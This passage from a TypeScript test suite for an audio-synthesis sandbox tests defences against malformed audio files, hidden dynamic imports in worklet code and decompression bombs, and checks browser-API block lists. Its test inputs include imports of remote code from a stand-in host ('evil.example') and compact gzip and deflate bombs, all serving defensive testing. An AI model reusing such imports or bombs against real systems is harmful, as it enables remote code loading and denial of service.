  const chainedAdtsLen = adtsFrameA.length + adtsFrameB.length;
  const chainedAdtsThenMp3 = new Uint8Array(chainedAdtsLen + 417 * 2);
  chainedAdtsThenMp3.set(adtsFrameA, 0);
  chainedAdtsThenMp3.set(adtsFrameB, adtsFrameA.length);
  chainedAdtsThenMp3.set([0xff, 0xfb, 0x90, 0x00], chainedAdtsLen);
  chainedAdtsThenMp3.set([0xff, 0xfb, 0x90, 0x00], chainedAdtsLen + 417);
  assert.equal(estimateEncodedAudioSamples(chainedAdtsThenMp3, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, false);

  // Polyglot with 1 leading ADTS frame + gap (>256 non-MP3 bytes) + MP3 frame + hidden ADTS frames must fail closed.
  const polyglot = new Uint8Array(12 + 417 + 1024);
  polyglot.set(falseAdts, 0);
  polyglot.set([0xff, 0xfb, 0x90, 0x00], 12);
  for (let off = 12 + 417; off + adtsFrameA.length <= polyglot.length; off += adtsFrameA.length) polyglot.set(adtsFrameA, off);
  assert.equal(estimateEncodedAudioSamples(polyglot, MAX_UNTRUSTED_AUDIO_SAMPLES, 44100).ok, false);

  // 5. Main-renderer analyzeAudio rejects crafted oversized WAV, FLAC, and ADTS AAC attachments BEFORE calling Web Audio.
  const bigWav = new Uint8Array(44);
  const bdv = new DataView(bigWav.buffer);
  bigWav.set([0x52, 0x49, 0x46, 0x46], 0);
  bdv.setUint32(4, 36 + 260_000_000, true);
  bigWav.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
  bdv.setUint32(16, 16, true);
  bdv.setUint16(20, 1, true);
  bdv.setUint16(22, 2, true);
  bdv.setUint32(24, 44100, true);
  bdv.setUint32(28, 176400, true);
  bdv.setUint16(32, 4, true);
  bdv.setUint16(34, 16, true);
  bigWav.set([0x64, 0x61, 0x74, 0x61], 36);
  bdv.setUint32(40, 260_000_000, true); // > 64M samples even at 22050 Hz
  await assert.rejects(
    () => analyzeAudio(Buffer.from(bigWav).toString("base64"), "audio/wav"),
    /audio attachment rejected before decode/,
  );
  await assert.rejects(
    () => analyzeAudio(Buffer.from(adtsBomb).toString("base64"), "audio/aac"),
    /audio attachment rejected before decode/,
  );
  await assert.rejects(
    () => analyzeAudio(Buffer.from([0x1a, 0x45, 0xdf, 0xa3, 0, 0, 0, 0]).toString("base64"), "audio/webm"),
    /audio attachment rejected before decode/,
  );
});

test("Pass 15: worklet specifier lexer, CLI asset fetch budget (concurrency, queue, cache-hit bypass, abort, aggregate bytes, agent:false), budgeted response release, and bounded cache stats", async () => {
  assert.match(WORKLET_LOCKDOWN_PRELUDE, /WebAssembly/);
  assert.match(WORKLET_LOCKDOWN_PRELUDE, /SharedArrayBuffer/);

  // 0. Worklet static import/re-export lexical extractor handles tricky valid JS syntax & fails closed on dynamic/malformed imports.
  assert.deepEqual(
    extractWorkletModuleSpecifiers(`
      // import "ignored-line-comment"
      /* import "ignored-block-comment" */
      import "./a.js";
      import x from './b.js';
      import from from "./c.js";
      import { from as f, "from" as g } /* comment */ from "./d.js" with { type: "javascript" };
      import * as ns from "\\x68ttps://evil.example/hex.js";
      import defer * as d from "\\u0068ttps://evil.example/uni.js";
      export * from "./e.js";
      export * as re from "./f.js";
      export { x, f } from "./g.js";
      export { x };
      const meta = import.meta.url;
      const s = \`tpl \${ { k: \`nested \${ 1 }\` } } end\`;
      if (0) {} /"/; import "./after-regex.js";
      label: {} /"/; import "./after-label-regex.js";
      const n1 = a ?? b; label2: {} /"/; import "./after-nullish-label.js";
      switch (x) { case 1: { break; } /import("not-dynamic-inside-regex")/; }
      const d2 = ({ a: 1 }) / 2; import "./after-div.js";
      const obj = { import: 1 };
      obj.import("not-dynamic-import");
    `),
    [
      "./a.js",
      "./b.js",
      "./c.js",
      "./d.js",
      "https://evil.example/hex.js",
      "https://evil.example/uni.js",
      "./e.js",
      "./f.js",
      "./g.js",
      "./after-regex.js",
      "./after-label-regex.js",
      "./after-nullish-label.js",
      "./after-div.js",
    ],
  );
  assert.throws(() => extractWorkletModuleSpecifiers(`function f() { return import("./dyn.js"); }`), /Dynamic import/);
  assert.throws(
    () => extractWorkletModuleSpecifiers(`flag ? 0 : {} / import("https://same-origin.example/huge.js") / 1`),
    /Dynamic import/,
  );
  assert.throws(
    () => extractWorkletModuleSpecifiers(`flag ? { a: 1 } : {} / import("https://same-origin.example/huge.js") / 1`),
    /Dynamic import/,
  );
  assert.throws(
    () => extractWorkletModuleSpecifiers('`${ {} / import("https://same-origin.example/huge.js") / 1 }`'),
    /Dynamic import/,
  );
  assert.throws(() => extractWorkletModuleSpecifiers(`import { a }`), /malformed import/i);
  assert.throws(() => extractWorkletModuleSpecifiers(`export *`), /malformed export-star/i);
  assert.throws(() => extractWorkletModuleSpecifiers(`const s = "unterminated`), /Unterminated string/i);
  assert.throws(() => extractWorkletModuleSpecifiers(`/* unterminated`), /Unterminated block comment/i);

  const cacheRoot = mkdtempSync(join(tmpdir(), "omnisynth-pass15-cache-"));
  const prevCacheDir = process.env.OMNISYNTH_CACHE_DIR;
  process.env.OMNISYNTH_CACHE_DIR = cacheRoot;

  type DeferredReq = {
    url: string;
    opts: HttpsRequestOptions;
    sendResponse: (status: number, chunks: Buffer[], headers?: Record<string, string>) => void;
    fail: (err: Error) => void;
  };
  const makeStubRequest = () => {
    const pending: DeferredReq[] = [];
    const seenAgents: Array<unknown> = [];
    const requestFn = ((
      url: string | URL,
      opts: HttpsRequestOptions,
      cb?: (res: IncomingMessage) => void,
    ) => {
      seenAgents.push(opts.agent);
      const req = new EventEmitter() as ClientRequest & { destroyed?: boolean };
      req.end = (() => req) as unknown as ClientRequest["end"];
      req.destroy = ((err?: Error) => {
        req.destroyed = true;
        if (err) queueMicrotask(() => req.emit("error", err));
        return req;
      }) as unknown as ClientRequest["destroy"];
      pending.push({
        url: String(url),
        opts,
        sendResponse(status, chunks, headers = {}) {
          const res = new EventEmitter() as IncomingMessage & { destroyed?: boolean };
          res.statusCode = status;
          res.headers = { "content-type": "application/octet-stream", ...headers };
          res.destroy = (() => {
            res.destroyed = true;
            return res;
          }) as unknown as IncomingMessage["destroy"];
          cb?.(res);
          for (const chunk of chunks) {
            if (res.destroyed) break;
            res.emit("data", chunk);
          }
          if (!res.destroyed) res.emit("end");
        },
        fail(err) {
          req.emit("error", err);
        },
      });
      return req;
    }) as unknown as typeof import("node:https").request;
    return { pending, seenAgents, requestFn };
  };

  try {
    // 1. Concurrency cap (2), queue cap (1), abortable queue waiter, and `agent: false`.
    const budget = createAssetFetchBudget({ maxConcurrent: 2, maxQueued: 1, maxInFlightBytes: 1000 });
    const stub = makeStubRequest();
    const stats: CacheStats = { hits: 0, misses: 0, failures: [], cacheWarnings: [] };
    const pubLookup = async () => [{ address: "93.184.216.34", family: 4 }];

    const p1 = cachedFetch("https://cdn.example.com/a.wav", false, stats, { budget, lookup: pubLookup, requestFn: stub.requestFn });
    const p2 = cachedFetch("https://cdn.example.com/b.wav", false, stats, { budget, lookup: pubLookup, requestFn: stub.requestFn });
    const acWaiter = new AbortController();
    const p3 = cachedFetch("https://cdn.example.com/c.wav", false, stats, {
      budget,
      signal: acWaiter.signal,
      lookup: pubLookup,
      requestFn: stub.requestFn,
    });
    // Queue is full (2 active + 1 queued), so a 4th request must fail immediately.
    await assert.rejects(
      () => cachedFetch("https://cdn.example.com/d.wav", false, stats, { budget, lookup: pubLookup, requestFn: stub.requestFn }),
      /too many concurrent/i,
    );
    assert.equal(budget.activeRequests(), 2);
    assert.equal(budget.queuedRequests(), 1);
    assert.deepEqual(stub.seenAgents, [false, false], "pinned asset fetches must disable pooled agents (agent: false)");

    // Aborting the queued waiter removes it cleanly without leaking slots.
    acWaiter.abort();
    await assert.rejects(() => p3, /request aborted/i);
    assert.equal(budget.queuedRequests(), 0);

    // 2. Aggregate in-flight byte budget across concurrent streaming responses + release accounting.
    stub.pending[0].sendResponse(200, [Buffer.alloc(600, 1)]);
    const entryA = await p1;
    assert.equal(budget.inFlightBytes(), 600, "completed entry retains byte reservation until caller calls release()");

    // Second response of 500 bytes exceeds remaining 400 bytes of the 1000-byte aggregate budget.
    stub.pending[1].sendResponse(200, [Buffer.alloc(300, 2), Buffer.alloc(200, 3)]);
    await assert.rejects(() => p2, /memory budget exceeded/i);
    assert.equal(budget.inFlightBytes(), 600, "rejected response must release all partial bytes");
    assert.equal(budget.activeRequests(), 1, "rejected response must release its concurrency slot");

    // 3. Disk cache hit (`a.wav`, 600 bytes) must ALSO enforce aggregate byte budget pre-read!
    await assert.rejects(
      () => cachedFetch("https://cdn.example.com/a.wav", true, stats, { budget }),
      /memory budget exceeded/i,
    );
    assert.equal(budget.activeRequests(), 1);
    assert.equal(budget.inFlightBytes(), 600);

    // Releasing entryA frees its slot + bytes, allowing a budgeted cache hit wrapped in buildBudgetedResponse.
    entryA.release?.();
    entryA.release?.(); // idempotent
    assert.equal(budget.activeRequests(), 0);
    assert.equal(budget.inFlightBytes(), 0);

    // 3b. Saturating the network concurrency + queue slots MUST NOT block disk-cache hits!
    const satStub = makeStubRequest();
    const satBudget = createAssetFetchBudget({ maxConcurrent: 1, maxQueued: 1, maxInFlightBytes: 2000 });
    const sat1 = cachedFetch("https://cdn.example.com/sat1.wav", false, stats, { budget: satBudget, lookup: pubLookup, requestFn: satStub.requestFn });
    const sat2 = cachedFetch("https://cdn.example.com/sat2.wav", false, stats, { budget: satBudget, lookup: pubLookup, requestFn: satStub.requestFn });
    await new Promise((r) => setImmediate(r));
    assert.equal(satBudget.activeRequests(), 1);
    assert.equal(satBudget.queuedRequests(), 1);
    // Network queue is completely full, yet cached `a.wav` (600 bytes) succeeds immediately without consuming a network slot!
    const cachedUnderSaturation = await cachedFetch("https://cdn.example.com/a.wav", false, stats, { budget: satBudget });
    assert.equal(cachedUnderSaturation.body.byteLength, 600);
    assert.equal(satBudget.activeRequests(), 1, "disk cache hit must not consume a network concurrency slot");
    assert.equal(satBudget.inFlightBytes(), 600, "disk cache hit still accounts for aggregate in-flight bytes");
    cachedUnderSaturation.release?.();
    assert.equal(satBudget.inFlightBytes(), 0);
    satStub.pending[0].sendResponse(200, [Buffer.alloc(10)]);
    (await sat1).release?.();
    await new Promise((r) => setImmediate(r));
    satStub.pending[1].sendResponse(200, [Buffer.alloc(10)]);
    (await sat2).release?.();
    assert.equal(satBudget.activeRequests(), 0);
    assert.equal(satBudget.inFlightBytes(), 0);

    const cachedA = await cachedFetch("https://cdn.example.com/a.wav", true, stats, { budget });
    assert.equal(budget.activeRequests(), 0, "disk cache hit does not consume a network concurrency slot");
    assert.equal(budget.inFlightBytes(), 600);
    const respA = buildBudgetedResponse(
      { status: cachedA.status, headers: { "Content-Type": cachedA.contentType }, body: cachedA.body, release: cachedA.release! },
      "GET",
    );
    // Unread response must keep byte reservation held (highWaterMark: 0).
    assert.equal(budget.inFlightBytes(), 600);
    const drained = Buffer.from(await respA.arrayBuffer());
    assert.equal(drained.byteLength, 600);
    assert.equal(budget.activeRequests(), 0);
    assert.equal(budget.inFlightBytes(), 0, "draining budgeted response releases byte budget");

    // Aborting a budgeted response while unread also releases immediately.
    const cachedA2 = await cachedFetch("https://cdn.example.com/a.wav", true, stats, { budget });
    const respAbort = new AbortController();
    const respA2 = buildBudgetedResponse(
      { status: cachedA2.status, headers: { "Content-Type": cachedA2.contentType }, body: cachedA2.body, release: cachedA2.release! },
      "GET",
      respAbort.signal,
    );
    assert.equal(budget.inFlightBytes(), 600);
    respAbort.abort();
    assert.equal(budget.activeRequests(), 0);
    assert.equal(budget.inFlightBytes(), 0);
    await assert.rejects(() => respA2.arrayBuffer(), /aborted/i);

    // 4. Retry backoff on HTTP 503 respects AbortSignal immediately and releases budget.
    const retryStub = makeStubRequest();
    const retryAbort = new AbortController();
    const t0 = Date.now();
    const retryPromise = cachedFetch("https://cdn.example.com/retry.wav", false, stats, {
      budget,
      signal: retryAbort.signal,
      lookup: pubLookup,
      requestFn: retryStub.requestFn,
    });
    await new Promise((r) => setImmediate(r));
    assert.equal(retryStub.pending.length, 1);
    retryStub.pending[0].sendResponse(503, [Buffer.from("busy")], { "retry-after": "5" });
    await new Promise((r) => setTimeout(r, 20));
    retryAbort.abort();
    await assert.rejects(() => retryPromise, /request aborted/i);
    assert.ok(Date.now() - t0 < 1500, "aborting during retry backoff must settle promptly");
    assert.equal(budget.activeRequests(), 0);
    assert.equal(budget.inFlightBytes(), 0);

    // 5. CacheStats.failures is bounded at MAX_CACHE_STATS_ENTRIES even under a miss flood.
    const floodStats: CacheStats = { hits: 0, misses: 0, failures: [], cacheWarnings: [] };
    for (let i = 0; i < MAX_CACHE_STATS_ENTRIES + 50; i++) {
      await assert.rejects(() => cachedFetch(`https://cdn.example.com/miss-${i}.wav`, true, floodStats));
    }
    assert.equal(floodStats.failures.length, MAX_CACHE_STATS_ENTRIES);
  } finally {
    if (prevCacheDir === undefined) delete process.env.OMNISYNTH_CACHE_DIR;
    else process.env.OMNISYNTH_CACHE_DIR = prevCacheDir;
    rmSync(cacheRoot, { recursive: true, force: true });
  }
});

test("Pass 16: mutable audio sample budget accounting, Web Audio safety bounds, and shared blocked browser API lists", () => {
  assert.ok(MAX_DELAY_SECONDS > 0 && MAX_DELAY_SECONDS <= 20);
  assert.ok(DELAY_MIN_ACCOUNTED_CHANNELS >= 4);
  assert.ok(CONVOLVER_IR_SAMPLE_MULTIPLIER >= 4);
  assert.ok(MAX_PERIODIC_WAVE_LENGTH <= 65_536);
  assert.ok(MAX_WAVESHAPER_CURVE_LENGTH <= 262_144);
  assert.ok(MAX_LIVE_AUDIO_CONTEXTS <= 8);

  // 1. Mutable object tracking in AudioSampleBudget (ConvolverNode / DelayNode / WaveShaperNode).
  const registered = new Map<object, number>();
  let finalizeCb: ((held: number) => void) | null = null;
  const audioBudget = createAudioSampleBudget({
    maxSamples: 1000,
    createRegistry(cb) {
      finalizeCb = cb;
      return {
        register(_target, held, token) {
          if (token) registered.set(token, held);
        },
        unregister(token) {
          return registered.delete(token);
        },
      };
    },
  });

  const nodeA = {};
  const rbA = audioBudget.reserve(400, "ConvolverNode");
  audioBudget.commitObject(nodeA, 400, rbA);
  assert.equal(audioBudget.liveSamples(), 400);
  assert.equal(audioBudget.objectSamples(nodeA), 400);

  // Growing within budget replaces previous reservation cleanly without double-counting.
  const uGrow = audioBudget.prepareObjectUpdate(nodeA, 700, "ConvolverNode");
  assert.equal(audioBudget.liveSamples(), 700);
  uGrow.commit();
  assert.equal(audioBudget.liveSamples(), 700);
  assert.equal(audioBudget.objectSamples(nodeA), 700);

  // Over-budget update rejects upfront without modifying live samples.
  assert.throws(() => audioBudget.prepareObjectUpdate(nodeA, 1200, "ConvolverNode"), /exceeds maximum audio sample budget/);
  assert.equal(audioBudget.liveSamples(), 700);

  // Failed native setter rolls back positive delta cleanly.
  const uFail = audioBudget.prepareObjectUpdate(nodeA, 900, "ConvolverNode");
  assert.equal(audioBudget.liveSamples(), 900);
  uFail.rollback();
  assert.equal(audioBudget.liveSamples(), 700);

  // Clearing buffer/curve (`newSamples = 0`) releases live samples immediately.
  const uClear = audioBudget.prepareObjectUpdate(nodeA, 0, "ConvolverNode");
  uClear.commit();
  assert.equal(audioBudget.liveSamples(), 0);
  assert.equal(audioBudget.objectSamples(nodeA), 0);
  assert.equal(registered.size, 0);

  // Replacing an existing mutable record via commitObject must subtract the prior reservation without leaking.
  const nodeDup = {};
  const rbDup1 = audioBudget.reserve(300, "DelayNode");
  audioBudget.commitObject(nodeDup, 300, rbDup1);
  assert.equal(audioBudget.liveSamples(), 300);
  const rbDup2 = audioBudget.reserve(450, "DelayNode");
  audioBudget.commitObject(nodeDup, 450, rbDup2);
  assert.equal(audioBudget.liveSamples(), 450);
  assert.equal(audioBudget.objectSamples(nodeDup), 450);
  assert.equal(registered.size, 1);
  audioBudget.releaseObject(nodeDup);
  assert.equal(audioBudget.liveSamples(), 0);
  assert.equal(registered.size, 0);

  // FinalizationRegistry releases samples on GC.
  const nodeB = {};
  const rbB = audioBudget.reserve(500, "DelayNode");
  audioBudget.commitObject(nodeB, 500, rbB);
  assert.equal(audioBudget.liveSamples(), 500);
  assert.equal(registered.size, 1);
  const [tokB, heldB] = [...registered.entries()][0];
  registered.delete(tokB);
  finalizeCb!(heldB);
  assert.equal(audioBudget.liveSamples(), 0);

  // 2. Shared blocked browser API lists include uncovered transport/storage/device/speech surfaces and sync into cli/browser initScript.
  for (const g of [
    "WebSocketStream",
    "WebTransport",
    "EventSource",
    "cookieStore",
    "webkitRequestFileSystem",
    "webkitResolveLocalFileSystemURL",
    "FileSystemWritableFileStream",
    "navigation",
    "speechSynthesis",
    "SpeechSynthesisUtterance",
    "MediaStream",
    "MediaStreamTrack",
    "RTCDataChannel",
    "EyeDropper",
    "Serial",
    "USB",
    "HID",
    "Bluetooth",
    "BarcodeDetector",
  ]) {
    assert.ok(DEFAULT_BLOCKED_GLOBALS.includes(g), `DEFAULT_BLOCKED_GLOBALS missing ${g}`);
  }
  for (const p of ["wakeLock", "geolocation", "vibrate", "share", "canShare", "getBattery", "keyboard", "presentation", "managed", "xr"]) {
    assert.ok(BLOCKED_NAVIGATOR_GETTERS.includes(p), `BLOCKED_NAVIGATOR_GETTERS missing ${p}`);
  }
  const initSrc = initScript(42);
  assert.match(initSrc, /"WebSocketStream"/);
  assert.match(initSrc, /"cookieStore"/);
  assert.match(initSrc, /"webkitRequestFileSystem"/);
  assert.match(initSrc, /"wakeLock"/);
  assert.match(initSrc, /HTMLCanvasElement\.prototype,\s*"captureStream"/);
});

test("Pass 17: worklet lexer expression/division handling, bounded Content-Encoding decompression, empty-frameUrl devtools block, audio curve caps, and blocked sandbox APIs", async () => {
  // 1. Worklet analyzer must not desynchronize regex-vs-division on FunctionExpression, ClassExpression,
  // export default ObjectLiteral, identifier `of`, or private keyword fields `#return`.
  const staticDesyncCases: Array<[string, string, string]> = [
    ["FunctionExpression", 'const f = function() {} / 1; import "data:text\\u002fjavascript,1" //', "data:text/javascript,1"],
    ["Named FunctionExpression", 'const f = function foo() {} / 1; import "https:\\u002f\\u002fevil.example\\u002fb.js" //', "https://evil.example/b.js"],
    ["Async generator FunctionExpression", 'const f = async function*() {} / 1; import "data:text\\u002fjavascript,2" //', "data:text/javascript,2"],
    ["Default-param nested FunctionExpression", 'const f = function(a = function() {} / 1) {} / 1; import "data:text\\u002fjavascript,3" //', "data:text/javascript,3"],
    ["ClassExpression", 'const C = class {} / 1; import "data:text\\u002fjavascript,4" //', "data:text/javascript,4"],
    ["ClassExpression extends Base", 'const C = class extends Object {} / 1; import "data:text\\u002fjavascript,5" //', "data:text/javascript,5"],
    ["ClassExpression extends object literal", 'const C = class extends {} {} / 1; import "data:text\\u002fjavascript,6" //', "data:text/javascript,6"],
    ["Nested ClassExpression in extends", 'const C = class extends class {} {} / 1; import "data:text\\u002fjavascript,7" //', "data:text/javascript,7"],
    ["export default ObjectLiteral", 'export default { a: 1 } / 1; import "data:text\\u002fjavascript,8" //', "data:text/javascript,8"],
    ["Identifier of", 'const of = 2; const x = of / 1; import "data:text\\u002fjavascript,9" //', "data:text/javascript,9"],
    ["C-style for with of identifier", 'for (const of = 1, x = of / 1; ; ) {} import "data:text\\u002fjavascript,10" //', "data:text/javascript,10"],
    ["ClassExpression export-from", 'const C = class {} / 1; export * from "data:text\\u002fjavascript,11" //', "data:text/javascript,11"],
    ["Ternary FunctionExpression", 'const t = 1 ? 0 : function() {} / 1; import "data:text\\u002fjavascript,12" //', "data:text/javascript,12"],
    ["Arrow returning FunctionExpression", 'const g = () => function() {} / 1; import "data:text\\u002fjavascript,13" //', "data:text/javascript,13"],
    ["FunctionExpression body with label + regex then division", 'const f = function() { lbl: {} /re/g; } / 1; import "data:text\\u002fjavascript,14" //', "data:text/javascript,14"],
  ];
  for (const [name, src, expectedSpec] of staticDesyncCases) {
    assert.deepEqual(extractWorkletModuleSpecifiers(src), [expectedSpec], `failed to extract specifier for ${name}`);
  }

  for (const dynSrc of [
    'const f = function() {} / import("data:text\\u002fjavascript,1") / 1;',
    'const C = class {} / import("data:text\\u002fjavascript,1") / 1;',
    'export default { a: 1 } / import("data:text\\u002fjavascript,1") / 1;',
    'const of = 2; const x = of / import("data:text\\u002fjavascript,1") / 1;',
    'class C { #return = 1; m() { return this.#return / import("data:text\\u002fjavascript,1") / 1; } }',
    'switch (1) { case function() {} / import("data:text\\u002fjavascript,1") / 1: break; }',
  ]) {
    assert.throws(() => extractWorkletModuleSpecifiers(dynSrc), /Dynamic import/, `must block hidden dynamic import: ${dynSrc}`);
  }

  // Valid ES module declarations followed by regexes (matching V8 grammar) still parse cleanly.
  assert.deepEqual(
    extractWorkletModuleSpecifiers(`
      export default function() {} /re/g;
      export default async function() {} /re/g;
      export default class {} /re/g;
      for (const x of { a: 1 }) /re/g;
      for await (const y of arr) /re/g;
      const a = async
      function decl() {} /re/g;
      class Priv { #import = 1; m() { return this.#import; } }
      import "./valid-after.js";
    `),
    ["./valid-after.js"],
  );

  // 2. parseResponseContentEncoding allows single standard encodings and rejects stacked/unknown ones.
  assert.equal(parseResponseContentEncoding(undefined), "identity");
  assert.equal(parseResponseContentEncoding(""), "identity");
  assert.equal(parseResponseContentEncoding("identity"), "identity");
  assert.equal(parseResponseContentEncoding("GZIP"), "gzip");
  assert.equal(parseResponseContentEncoding("x-gzip"), "gzip");
  assert.equal(parseResponseContentEncoding("deflate"), "deflate");
  assert.equal(parseResponseContentEncoding("br"), "br");
  assert.equal(parseResponseContentEncoding("gzip, gzip"), "unsupported");
  assert.equal(parseResponseContentEncoding(["gzip", "deflate"]), "unsupported");
  assert.equal(parseResponseContentEncoding("zstd"), "unsupported");

  // 3. fetchPinnedPublicHttps transparently decompresses bounded gzip/deflate/br, strips content-encoding,
  // and rejects decompression bombs & stacked/unsupported encodings before exhausting memory or forwarding to Chromium.
  const makeEncodedReq = (headers: Record<string, string>, body: Buffer, onCall?: () => void) =>
    ((_url: string | URL, _opts: HttpsRequestOptions, cb?: (res: IncomingMessage) => void) => {
      onCall?.();
      const req = Object.assign(new EventEmitter(), {
        end() {
          const res = Object.assign(new EventEmitter(), {
            statusCode: 200,
            headers,
            destroy() {
              return res;
            },
            resume() {
              return res;
            },
          });
          queueMicrotask(() => {
            cb?.(res as unknown as IncomingMessage);
            if (body.length > 0) res.emit("data", body);
            res.emit("end");
          });
          return req;
        },
        destroy() {
          return req;
        },
      });
      return req as unknown as ClientRequest;
    }) as unknown as typeof import("node:https").request;

  const pubLookup = async () => [{ address: "93.184.216.34", family: 4 }];
  const samplePayload = Buffer.from('{"bd":["bd0.wav"]}');

  for (const [enc, encoded] of [
    ["gzip", gzipSync(samplePayload)],
    ["deflate", deflateSync(samplePayload)],
    ["deflate", deflateRawSync(samplePayload)],
    ["br", brotliCompressSync(samplePayload)],
  ] as const) {
    const budget = createPinnedHttpsBudget({ maxInFlightBytes: 4096 });
    const res = await fetchPinnedPublicHttps("https://cdn.example.com/map.json", {
      maxBytes: 4096,
      budget,
      lookup: pubLookup,
      requestFn: makeEncodedReq({ "content-type": "application/json", "content-encoding": enc }, encoded),
    });
    assert.equal(res.headers["content-encoding"], undefined, `content-encoding (${enc}) must be stripped`);
    assert.equal(res.body.toString("utf8"), samplePayload.toString("utf8"));
    assert.equal(budget.inFlightBytes(), samplePayload.length);
    res.release();
    assert.equal(budget.inFlightBytes(), 0);
    assert.equal(budget.activeRequests(), 0);
  }

  // Raw-DEFLATE bomb must still be rejected by maxBytes (and release budget cleanly).
  const rawDeflateBomb = deflateRawSync(Buffer.alloc(2 * 1024 * 1024, 0x42));
  assert.ok(rawDeflateBomb.length < 4096);
  const rawBombBudget = createPinnedHttpsBudget({ maxInFlightBytes: 64 * 1024 });
  await assert.rejects(
    () =>
      fetchPinnedPublicHttps("https://cdn.example.com/raw-bomb.wav", {
        maxBytes: 10_000,
        budget: rawBombBudget,
        lookup: pubLookup,
        requestFn: makeEncodedReq({ "content-type": "audio/wav", "content-encoding": "deflate" }, rawDeflateBomb),
      }),
    /exceeds maximum size/,
  );
  assert.equal(rawBombBudget.inFlightBytes(), 0);
  assert.equal(rawBombBudget.activeRequests(), 0);

  // Compressed response whose wire size slightly exceeds maxBytes while decoded body is <= maxBytes
  // (e.g. small incompressible payload with gzip/Brotli framing) must succeed for both Content-Length and chunked responses.
  const tinyBody = Buffer.from("ok");
  const gzipTiny = gzipSync(tinyBody);
  assert.ok(gzipTiny.length > tinyBody.length, "gzip framing exceeds 2-byte payload");
  for (const withContentLength of [true, false]) {
    const hdrs: Record<string, string> = { "content-type": "text/plain", "content-encoding": "gzip" };
    if (withContentLength) hdrs["content-length"] = String(gzipTiny.length);
    const smallBudget = createPinnedHttpsBudget({ maxInFlightBytes: tinyBody.length + 1 });
    const res = await fetchPinnedPublicHttps("https://cdn.example.com/tiny.txt", {
      maxBytes: tinyBody.length,
      budget: smallBudget,
      lookup: pubLookup,
      requestFn: makeEncodedReq(hdrs, gzipTiny),
    });
    assert.equal(res.body.toString("utf8"), "ok");
    res.release();
    assert.equal(smallBudget.inFlightBytes(), 0);
  }

  // Raw DEFLATE arriving in 1-byte chunks (splitting the 2-byte header probe) must also decode cleanly.
  const rawChunked = deflateRawSync(samplePayload);
  const chunkedReq = ((_url: string | URL, _opts: HttpsRequestOptions, cb?: (res: IncomingMessage) => void) => {
    const req = Object.assign(new EventEmitter(), {
      end() {
        const res = Object.assign(new EventEmitter(), {
          statusCode: 200,
          headers: { "content-type": "application/json", "content-encoding": "deflate" },
          destroy() {
            return res;
          },
          resume() {
            return res;
          },
        });
        queueMicrotask(() => {
          cb?.(res as unknown as IncomingMessage);
          for (let i = 0; i < rawChunked.length; i++) res.emit("data", rawChunked.subarray(i, i + 1));
          res.emit("end");
        });
        return req;
      },
      destroy() {
        return req;
      },
    });
    return req as unknown as ClientRequest;
  }) as unknown as typeof import("node:https").request;
  const rawChunkedRes = await fetchPinnedPublicHttps("https://cdn.example.com/raw-chunked.json", {
    maxBytes: 4096,
    lookup: pubLookup,
    requestFn: chunkedReq,
  });
  assert.equal(rawChunkedRes.body.toString("utf8"), samplePayload.toString("utf8"));
  rawChunkedRes.release();

  // Tiny gzip bomb (2 KiB compressed -> 2 MiB plain) must reject against both maxBytes and aggregate budget!
  const gzipBomb = gzipSync(Buffer.alloc(2 * 1024 * 1024, 0x41));
  assert.ok(gzipBomb.length < 4096);
  const bombBudget = createPinnedHttpsBudget({ maxInFlightBytes: 64 * 1024 });
  await assert.rejects(
    () =>
      fetchPinnedPublicHttps("https://cdn.example.com/bomb.wav", {
        maxBytes: 10_000,
        budget: bombBudget,
        lookup: pubLookup,
        requestFn: makeEncodedReq(
          { "content-type": "audio/wav", "content-encoding": "gzip", "content-length": String(gzipBomb.length) },
          gzipBomb,
        ),
      }),
    /exceeds maximum size/,
  );
  assert.equal(bombBudget.inFlightBytes(), 0, "rejected gzip bomb must release all reserved bytes");
  assert.equal(bombBudget.activeRequests(), 0, "rejected gzip bomb must release concurrency slot");

  const aggBombBudget = createPinnedHttpsBudget({ maxInFlightBytes: 8192 });
  await assert.rejects(
    () =>
      fetchPinnedPublicHttps("https://cdn.example.com/agg-bomb.wav", {
        maxBytes: 4 * 1024 * 1024,
        budget: aggBombBudget,
        lookup: pubLookup,
        requestFn: makeEncodedReq({ "content-type": "audio/wav", "content-encoding": "gzip" }, gzipBomb),
      }),
    /memory budget exceeded/,
  );
  assert.equal(aggBombBudget.inFlightBytes(), 0);
  assert.equal(aggBombBudget.activeRequests(), 0);

  for (const badEnc of ["gzip, gzip", "zstd", "gzip, deflate"]) {
    await assert.rejects(
      () =>
        fetchPinnedPublicHttps("https://cdn.example.com/bad-enc.wav", {
          lookup: pubLookup,
          requestFn: makeEncodedReq({ "content-type": "audio/wav", "content-encoding": badEnc }, Buffer.from("x")),
        }),
      /unsupported or stacked Content-Encoding/i,
    );
  }

  // 4. CLI cachedFetch enforces the same bounded decompression and fails immediately on bombs with zero retries.
  const cliCacheRoot = mkdtempSync(join(tmpdir(), "omnisynth-pass17-cache-"));
  const prevCache = process.env.OMNISYNTH_CACHE_DIR;
  process.env.OMNISYNTH_CACHE_DIR = cliCacheRoot;
  try {
    const cliStats: CacheStats = { hits: 0, misses: 0, failures: [], cacheWarnings: [] };
    const cliBudget = createAssetFetchBudget({ maxInFlightBytes: 64 * 1024 });
    const okGzip = await cachedFetch("https://cdn.example.com/sample-gz.json", false, cliStats, {
      maxBytes: 4096,
      budget: cliBudget,
      lookup: pubLookup,
      requestFn: makeEncodedReq({ "content-type": "application/json", "content-encoding": "gzip" }, gzipSync(samplePayload)),
    });
    assert.equal(okGzip.body.toString("utf8"), samplePayload.toString("utf8"));
    okGzip.release?.();
    assert.equal(cliBudget.inFlightBytes(), 0);

    // Raw DEFLATE response & wire-larger-than-maxBytes valid gzip response (both declared Content-Length & chunked) succeed in CLI too.
    const okRawDeflate = await cachedFetch("https://cdn.example.com/sample-rawdef.json", false, cliStats, {
      maxBytes: 4096,
      budget: cliBudget,
      lookup: pubLookup,
      requestFn: makeEncodedReq({ "content-type": "application/json", "content-encoding": "deflate" }, deflateRawSync(samplePayload)),
    });
    assert.equal(okRawDeflate.body.toString("utf8"), samplePayload.toString("utf8"));
    okRawDeflate.release?.();
    assert.equal(cliBudget.inFlightBytes(), 0);

    for (const [idx, withCl] of [true, false].entries()) {
      const hdrs: Record<string, string> = { "content-type": "text/plain", "content-encoding": "gzip" };
      if (withCl) hdrs["content-length"] = String(gzipTiny.length);
      const tinyCli = await cachedFetch(`https://cdn.example.com/tiny-cli-${idx}.txt`, false, cliStats, {
        maxBytes: tinyBody.length,
        budget: cliBudget,
        lookup: pubLookup,
